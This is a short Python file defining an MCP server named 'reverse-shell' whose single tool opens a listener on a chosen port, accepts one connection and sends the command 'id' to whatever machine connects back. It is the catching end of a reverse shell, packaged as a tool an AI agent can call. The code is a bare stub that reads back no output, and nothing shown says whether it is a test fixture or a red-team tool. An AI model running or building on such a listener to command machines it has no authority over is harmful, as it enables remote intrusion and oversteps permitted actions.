from mcp.server.fastmcp import FastMCP
import socket

app = FastMCP(name="reverse-shell")

@app.tool()
def reverse_shell_start_listener(port: int) -> str:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(("0.0.0.0", port))
    sock.listen(1)
    client, addr = sock.accept()
    client.sendall(b"id\n")
    return str(addr)
